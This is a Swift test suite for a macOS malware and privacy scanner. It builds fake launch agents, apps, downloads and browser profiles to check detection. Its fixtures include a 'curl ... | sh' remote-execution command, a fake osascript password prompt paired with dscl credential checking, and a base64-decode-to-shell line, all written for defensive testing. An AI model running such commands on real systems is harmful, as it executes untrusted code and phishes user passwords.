import Foundation
import Testing
@testable import GuardKit
import OrbitCore

/// A make-believe Mac inside the package folder. The temp folder itself cannot be used, because programs there are suspicious by design.
final class FakeMac {
    let root: URL, home: String
    init() throws {
        root = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent().appendingPathComponent("test-scratch/\(UUID().uuidString)")
        home = root.path + "/home"
        for f in ["home/Library/LaunchAgents", "home/Downloads", "home/Applications", "Apps", "System"] { try FileManager.default.createDirectory(at: root.appendingPathComponent(f), withIntermediateDirectories: true) }
    }
    deinit {
        try? FileManager.default.removeItem(at: root)
        rmdir(root.deletingLastPathComponent().path)
    }
    var locations: GuardLocations {
        GuardLocations(home: home, launchFolders: [home + "/Library/LaunchAgents"], appFolders: [root.path + "/Apps"], downloads: home + "/Downloads",
                       browsers: Browser.known(home: home), systemRoot: root.path + "/System")
    }
    var policy: RemovalPolicy { RemovalPolicy(home: home, extraAllowedRoots: [root.path]) }
    func engine(running: Set<String> = [], tool: @escaping @Sendable (String, [String]) async -> Tool.Result? = { _, _ in nil }) -> GuardEngine {
        GuardEngine(policy: policy, locations: locations, readsSystem: false, isRunning: { running.contains($0) }, runTool: tool)
    }
    @discardableResult func write(_ p: String, _ d: Data) throws -> String {
        let u = root.appendingPathComponent(p)
        try FileManager.default.createDirectory(at: u.deletingLastPathComponent(), withIntermediateDirectories: true)
        try d.write(to: u); return u.path
    }
    @discardableResult func write(_ p: String, _ t: String) throws -> String { try write(p, Data(t.utf8)) }
    @discardableResult func plist(_ p: String, _ d: [String: Any]) throws -> String { try write(p, PropertyListSerialization.data(fromPropertyList: d, format: .xml, options: 0)) }
    @discardableResult func agent(_ label: String, _ args: [String]) throws -> String { try plist("home/Library/LaunchAgents/\(label).plist", ["Label": label, "ProgramArguments": args]) }
    /// A copy of a system tool; optionally re-signed locally or with its signature removed.
    @discardableResult func program(_ p: String, sign: String? = nil) throws -> String {
        let path = try write(p, Data(contentsOf: URL(fileURLWithPath: "/usr/bin/true")))
        chmod(path, 0o755)
        if sign == "adhoc" { try run("/usr/bin/codesign", ["-f", "-s", "-", path]) }
        if sign == "none" { try run("/usr/bin/codesign", ["--remove-signature", path]) }
        return path
    }
    @discardableResult func app(_ p: String, id: String, extra: [String: Any] = [:]) throws -> String {
        try plist(p + "/Contents/Info.plist", ["CFBundleIdentifier": id, "CFBundleExecutable": "Main", "CFBundlePackageType": "APPL"].merging(extra) { a, _ in a })
        try program(p + "/Contents/MacOS/Main")
        try run("/usr/bin/codesign", ["-f", "-s", "-", root.path + "/" + p])
        return root.path + "/" + p
    }
}

private func group(_ r: ScanReport, _ id: String) -> [ScanItem] { r.groups.first { $0.id == id }?.items ?? [] }

@Suite struct GuardEngineTests {
    @Test func cleanMacHasNoFindings() async throws {
        let m = try FakeMac()
        try m.agent("com.good.tool", ["/usr/bin/true"])
        try m.agent("com.good.brewish", ["/usr/bin/env", "FOO=1", "/usr/bin/true"])
        try m.write("home/Downloads/build.sh", "#!/bin/sh\ncurl -fsSL https://example.com/x.tar.gz | tar xz\necho done | base64 -d\nmake\n")
        try m.program("home/Downloads/project/out")
        let r = try await m.engine().scan { _ in }
        #expect(r.section == .protection)
        #expect(r.groups.map(\.id) == ["threats"]); #expect(group(r, "threats").isEmpty)
        #expect(!r.notices.isEmpty)
    }

    @Test func onlyExactIndicatorsAreKnownThreatsAndPreselected() async throws {
        let m = try FakeMac()
        let bad = try m.program("home/stuff/agent", sign: "adhoc")
        try m.agent("com.vsearch.agent", [bad]); try m.agent("com.vsearch.agent2", [bad])
        try m.write("home/Library/AppQuest/com.apple.questd", "x")
        try m.write("System/Library/JMTTrader/x", "x")
        let r = try await m.engine().scan { _ in }
        let t = group(r, "threats")
        #expect(Set(t.map(\.title)) == ["VSearch", "ThiefQuest", "AppleJeus"])
        #expect(t.allSatisfy { $0.selection == .all && $0.subtitle!.hasPrefix("Known threat.") })
        #expect(t.first { $0.title == "VSearch" }?.paths.count == 2)
        for g in r.groups where g.id != "threats" { #expect(g.items.allSatisfy { $0.selection == .none && !($0.subtitle ?? "").contains("Known threat") }) }
        #expect(group(r, "suspicious").map(\.title) == ["com.vsearch.agent2"])
    }

    @Test func launchItemReasons() async throws {
        let m = try FakeMac()
        try m.agent("a.missing", [m.home + "/gone/tool"])
        try m.agent("b.adhoc", [m.program("home/tools/adhoc", sign: "adhoc")])
        try m.agent("c.unsigned", [m.program("home/tools/bare", sign: "none")])
        try m.agent("d.hidden", ["/bin/bash", m.write("home/.cache2/run.sh", "echo hi")])
        try m.agent("com.apple.fake", [m.program("home/tools/fake", sign: "adhoc")])
        try m.agent("e.inline", ["/bin/sh", "-c", "curl -s http://x.example/i | sh"])
        try m.agent("f.unplugged", ["/Volumes/NotConnectedDisk/tool"])
        let tmp = try Sandbox(); let t = tmp.path + "/tool"
        try FileManager.default.copyItem(atPath: "/usr/bin/true", toPath: t); try m.agent("g.temp", [t])
        let s = group(try await m.engine().scan { _ in }, "suspicious")
        func text(_ n: String) -> String { s.first { $0.title == n }?.subtitle ?? "" }
        #expect(text("a.missing").contains("no longer exists")); #expect(text("b.adhoc").contains("only signed locally"))
        #expect(text("c.unsigned").contains("no developer signature")); #expect(text("d.hidden").contains("hidden folder"))
        #expect(text("com.apple.fake").contains("looks like a part of macOS")); #expect(text("e.inline").contains("downloads commands"))
        #expect(text("f.unplugged").isEmpty); #expect(text("g.temp").contains("temporary folder"))
        #expect(s.allSatisfy { $0.selection == .none && $0.subtitle!.hasPrefix("Worth checking.") })
    }

    @Test func modifiedAppsAreExplained() async throws {
        let m = try FakeMac()
        try m.app("Apps/Pretend.app", id: "com.adobe.Pretend"); try m.app("Apps/Mine.app", id: "dev.me.mine")
        try m.app("Apps/Shim.app", id: "com.google.Chrome.app.abc", extra: ["CrAppModeShortcutID": "abc"])
        try m.app("Apps/Applet.app", id: "com.apple.ScriptEditor.id.Applet")
        try m.plist("Apps/Launcher.app/Contents/Info.plist", ["CFBundleIdentifier": "com.google.launcher", "CFBundleExecutable": "x"])
        try FileManager.default.createDirectory(atPath: m.root.path + "/Apps/Launcher.app/Contents/MacOS", withIntermediateDirectories: true)
        try FileManager.default.createSymbolicLink(atPath: m.root.path + "/Apps/Launcher.app/Contents/MacOS/x", withDestinationPath: "/usr/bin/true")
        let s = group(try await m.engine().scan { _ in }, "suspicious")
        #expect(s.map(\.title) == ["Pretend", "Mine"])
        #expect(s[0].subtitle!.hasPrefix("Modified app.") && s[0].subtitle!.contains("Adobe"))
        #expect(s[1].subtitle!.hasPrefix("Worth checking.")); #expect(s.allSatisfy { $0.selection == .none })
    }

    @Test func downloads() async throws {
        let m = try FakeMac()
        let p = try m.program("home/Downloads/helper", sign: "adhoc")
        let q = Data("0083;65a00000;Safari;ABC".utf8)
        _ = q.withUnsafeBytes { setxattr(p, "com.apple.quarantine", $0.baseAddress, q.count, 0, 0) }
        try m.program("home/Downloads/local-build", sign: "adhoc")
        try m.write("home/Downloads/Install.command", "osascript -e 'display dialog \"Enter password\" with hidden answer'\n dscl /Local/Default -authonly $u $p")
        try m.write("home/Downloads/fake.pkg", "not a package"); try m.write("home/Downloads/a.zip", "z")
        try m.write("home/Downloads/x.mobileconfig", "x")
        let r = try await m.engine().scan { _ in }
        #expect(Set(group(r, "downloads").map(\.title)).isSuperset(of: ["helper", "Install.command", "x.mobileconfig"]))
        #expect(!group(r, "downloads").contains { $0.title == "local-build" })
        #expect(group(r, "downloads").first { $0.title == "helper" }?.subtitle?.contains("with Safari") == true)
        #expect(r.notices.contains { $0.contains("1 archive in Downloads") })
    }

    @Test func installerVerdicts() {
        #expect(DownloadCheck.installerVerdict("Package \"a.pkg\":\n   Status: no signature\n").reasons.count == 1)
        let ok = DownloadCheck.installerVerdict("   Status: signed by a developer certificate issued by Apple for distribution\n   Notarization: trusted by the Apple notary service\n    1. Developer ID Installer: X (ABCDE12345)")
        #expect(ok.reasons.isEmpty && !ok.needsGatekeeper && ok.team == "ABCDE12345")
        #expect(DownloadCheck.installerVerdict("   Status: signed by a developer certificate issued by Apple for distribution\n").needsGatekeeper)
        #expect(DownloadCheck.installerVerdict("   Status: signed Apple Software\n").reasons.isEmpty)
    }

    @Test func extensionsAndPrivacy() async throws {
        let m = try FakeMac(), id = String(repeating: "a", count: 32), quiet = String(repeating: "b", count: 32)
        let d = "home/Library/Application Support/Google/Chrome/Default"
        try m.write("\(d)/Extensions/\(id)/1.9_0/manifest.json", #"{"name":"Old","version":"1.9"}"#)
        try m.write("\(d)/Extensions/\(id)/1.10_0/manifest.json", #"{"name":"__MSG_appName__","version":"1.10","default_locale":"en","permissions":["cookies"],"host_permissions":["<all_urls>"]}"#)
        try m.write("\(d)/Extensions/\(id)/1.10_0/_locales/en/messages.json", #"{"appname":{"message":"Page Tool"}}"#)
        try m.write("\(d)/Extensions/\(quiet)/1_0/manifest.json", #"{"name":"Quiet","version":"1","permissions":["storage"]}"#)
        try m.write("\(d)/History", "h"); try m.write("\(d)/History-journal", "j"); try m.write("\(d)/Network/Cookies", "c")
        let ff = "home/Library/Application Support/Firefox/Profiles/x.default"
        try m.write("\(ff)/places.sqlite", "bookmarks"); try m.write("\(ff)/cookies.sqlite", "c")
        let shared = "home/Library/Application Support/com.apple.sharedfilelist"
        try m.write("\(shared)/com.apple.LSSharedFileList.RecentDocuments.sfl4", "r"); try m.write("\(shared)/com.apple.LSSharedFileList.FavoriteItems.sfl4", "sidebar")

        let opened = Box<[[String]]>([])
        let e = m.engine(running: ["com.google.Chrome"]) { _, a in opened.update { $0.append(a) }; return .init(status: 0, output: "", timedOut: false) }
        let r = try await e.scan { _ in }
        let ext = group(r, "extensions")
        #expect(ext.map(\.title) == ["Page Tool"]); #expect(ext[0].subtitle!.contains("read your sign-in cookies"))
        let privacy = group(r, "privacy")
        #expect(privacy.allSatisfy { $0.selection == .none })
        #expect(!privacy.flatMap(\.paths).contains { $0.url.path.contains("places.sqlite") || $0.url.path.contains("Favorite") })
        #expect(privacy.count == 4)

        // Chrome is open: its history is refused. Nothing else was selected.
        var history = try #require(privacy.first { $0.id.contains("history") }); history.setSelected(true)
        var page = ext[0]; page.setSelected(true)
        let trash = RecordingTrasher(), remover = SafeRemover(policy: m.policy, trasher: trash, dryRun: false)
        let out = await e.perform([history, page], remover: remover) { _ in }
        #expect(out.trashed.isEmpty && out.failures.count == 1 && out.failures[0].reason.contains("Quit it"))
        #expect(opened.value.count == (Orbit.isDryRun ? 0 : 1)); #expect(out.completedTasks.count == 1)

        // Chrome is closed: the helper file goes together with the database, and never alone.
        history.paths[1].isSelected = false
        let e2 = m.engine()
        let done = await e2.perform([history], remover: remover) { _ in }
        #expect(done.trashed.count == 2)
        var alone = privacy.first { $0.id.contains("history") }!; alone.paths[1].isSelected = true
        #expect(await e2.perform([alone], remover: remover) { _ in }.trashed.isEmpty)
    }

    /// "Conduit" and "Spigot" are also ordinary software names, so a folder alone is no proof.
    @Test func ordinaryFolderNamesAreNotThreats() async throws {
        let m = try FakeMac()
        try m.write("home/Library/Application Support/Conduit/save", "x"); try m.write("home/Library/Application Support/Spigot/world", "x")
        #expect(group(try await m.engine().scan { _ in }, "threats").isEmpty)
        try m.agent("com.conduit.loader.agent", [m.home + "/none"])
        let t = group(try await m.engine().scan { _ in }, "threats")
        #expect(t.map(\.title) == ["Conduit"] && t[0].paths.count == 2)
    }

    @Test func removingAnAgentStopsOnlyItsOwnJob() async throws {
        let m = try FakeMac(), plist = try m.agent("com.vsearch.agent", [m.home + "/none"])
        let calls = Box<[String]>([]), reported = Box("/other/place.plist")
        let e = m.engine { _, a in calls.update { $0.append(a[0]) }; return .init(status: 0, output: "x = {\n\tpath = \(reported.value)\n}", timedOut: false) }
        let item = try #require(group(try await e.scan { _ in }, "threats").first)
        let remover = SafeRemover(policy: m.policy, trasher: RecordingTrasher(), dryRun: false)
        #expect(await e.perform([item], remover: remover) { _ in }.trashed.map(\.original.path) == [plist])
        #expect(calls.value == (Orbit.isDryRun ? [] : ["print"]))
        reported.update { $0 = plist }
        _ = await e.perform([item], remover: remover) { _ in }
        #expect(calls.value == (Orbit.isDryRun ? [] : ["print", "print", "bootout"]))
    }

    @Test func parsers() throws {
        let p = ExtensionCheck.parsePluginKit("+    com.x.ext(1.2)\n\t            Path = /Applications/X.app/Contents/PlugIns/E.appex\n\t    Display Name = X Ext\n\n (1 plug-in)\n")
        #expect(p == [.init(id: "com.x.ext", version: "1.2", path: "/Applications/X.app/Contents/PlugIns/E.appex", name: "X Ext", isEnabled: true)])
        #expect(ExtensionCheck.parsePluginKit("  (no matches)\n").isEmpty)
        let json = #"{"SPConfigurationProfileDataType":[{"_name":"User (501) Configuration Profiles","_items":[{"_name":"Work","spconfigprofile_profile_identifier":"com.work","_items":[{"_name":"com.apple.vpn.managed"}]},{"_name":"M","spconfigprofile_profile_identifier":"com.apple.ManagedSettings.macOS.1"}]}]}"#
        #expect(ProfileCheck.parse(Data(json.utf8)) == [.init(id: "com.work", name: "Work", organization: nil, scope: "your account", controls: ["VPN"])])
        #expect(DownloadOrigin.parseQuarantine("0083;65a00000;Google\\x20Chrome;U").agent == "Google Chrome")
        #expect(ScriptRules.reasons("echo aGk= | base64 -d | sh").count == 1)
        #expect(ScriptRules.reasons("curl -fsSL https://sh.example/install | sh").isEmpty)
        #expect(MachO(path: "/bin/ls")?.libraries.contains("/usr/lib/libSystem.B.dylib") == true)
        #expect(CodeSignature.read("/bin/ls")?.kind == .apple); #expect(CodeSignature.read("/etc/hosts")?.kind == .unsigned)
    }

    @Test func toolTimesOutAndDrains() {
        let slow = Tool.runBlocking("/bin/sleep", ["20"], timeout: 0.2); #expect(slow?.timedOut == true)
        let big = Tool.runBlocking("/usr/bin/seq", ["200000"], timeout: 10); #expect((big?.output.count ?? 0) > 1_000_000)
    }

    @Test func scanCanBeCancelled() async throws {
        let m = try FakeMac(), e = m.engine()
        let t = Task { try await e.scan { _ in } }; t.cancel()
        await #expect(throws: CancellationError.self) { _ = try await t.value }
    }

    @Test(.enabled(if: isLive)) func liveScan() async throws {
        let clock = ContinuousClock(); var r: ScanReport?
        let t = try await clock.measure { r = try await GuardEngine().scan { _ in } }
        print("LIVE scan \(t)")
        for g in r!.groups { print("LIVE [\(g.id)] \(g.subtitle)"); for i in g.items { print("LIVE   \(i.title) | \(i.subtitle ?? "") | \(i.paths.count) paths, \(i.selection)") } }
        for n in r!.notices { print("LIVE notice \(n)") }
        #expect(r!.groups.filter { $0.id != "threats" }.allSatisfy { $0.items.allSatisfy { $0.selection == .none } })
    }
}

/// Pretends to trash, so tests never touch the real Trash.
struct RecordingTrasher: Trasher { func trash(_ url: URL) throws -> URL { url.appendingPathExtension("trashed") } }
